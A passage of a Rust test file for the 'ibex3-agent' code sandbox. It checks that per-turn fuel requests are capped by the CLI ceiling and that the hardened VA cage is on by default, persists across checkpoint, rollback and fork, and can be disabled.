    let bin = env!("CARGO_BIN_EXE_ibex3-agent");
    let mut child = Command::new(bin)
        .args(["--max-heap-mb", "16", "--fuel", "20000"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ibex3-agent");
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    writeln!(
        stdin,
        r#"{{"type":"run","id":"ceil1","code":"let s = 0; for (let i = 0; i < 500000; i++) s += i; return s;","fuel":500000000}}"#
    )
    .unwrap();
    stdin.flush().unwrap();
    let mut line = String::new();
    stdout.read_line(&mut line).unwrap();
    let frame = JsonValue::parse(line.trim()).unwrap();
    assert_eq!(frame.get("ok").and_then(JsonValue::as_bool), Some(false));
    assert_eq!(
        frame.get("exitCode").and_then(JsonValue::as_f64),
        Some(3.0),
        "per-turn fuel request must not exceed CLI --fuel ceiling: {line}"
    );
    drop(stdin);
    assert!(child.wait().unwrap().success());
}

#[test]
fn pass4_hardened_va_cage_enabled_by_default_and_cli_override() {
    let expect_hardened = cfg!(all(unix, target_pointer_width = "64", not(target_os = "ios")));
    let default_cfg = AgentSandboxConfig::default();
    assert_eq!(default_cfg.hardened_va_cage, expect_hardened);

    // AgentSession boots with hardened VA cage by default and preserves it across checkpoint/rollback/fork.
    let mut session = AgentSession::new(
        ToolRegistry::new(),
        default_cfg,
        Arc::new(TaskBudget::default()),
    )
    .unwrap();
    assert_eq!(session.vm().heap.is_hardened_va_cage(), expect_hardened);
    let r1 = session.eval("const v = 10; return v;", "t1.ts");
    assert!(r1.ok);
    let ckpt = session.checkpoint().unwrap();
    let _ = session.eval("const w = 99; return w;", "t2.ts");
    session.rollback(&ckpt).unwrap();
    assert_eq!(session.vm().heap.is_hardened_va_cage(), expect_hardened);
    let mut forked = session.fork().unwrap();
    assert_eq!(forked.vm().heap.is_hardened_va_cage(), expect_hardened);
    let r2 = forked.eval("return v + 5;", "t3.ts");
    assert!(r2.ok);
    assert_eq!(r2.result_json, Some(JsonValue::Number(15.0)));

    // Explicit opt-out (`hardened_va_cage: false`) works cleanly.
    let opt_out = AgentSession::new(
        ToolRegistry::new(),
        AgentSandboxConfig {
            hardened_va_cage: false,
            ..AgentSandboxConfig::default()
        },
        Arc::new(TaskBudget::default()),
    )
    .unwrap();
    assert!(!opt_out.vm().heap.is_hardened_va_cage());

    // `ibex3-agent --no-hardened-va-cage` runs cleanly end-to-end.
    let bin = env!("CARGO_BIN_EXE_ibex3-agent");
    let mut child = Command::new(bin)
        .args(["--max-heap-mb", "16", "--no-hardened-va-cage"])
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn ibex3-agent");
    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());
    writeln!(stdin, r#"{{"type":"run","id":"va1","code":"return 6 * 7;"}}"#).unwrap();
    stdin.flush().unwrap();
    let mut line = String::new();
    stdout.read_line(&mut line).unwrap();
    let frame = JsonValue::parse(line.trim()).unwrap();
    assert_eq!(frame.get("ok").and_then(JsonValue::as_bool), Some(true));
    assert_eq!(frame.get("result").and_then(JsonValue::as_f64), Some(42.0));
    drop(stdin);
    assert!(child.wait().unwrap().success());
}
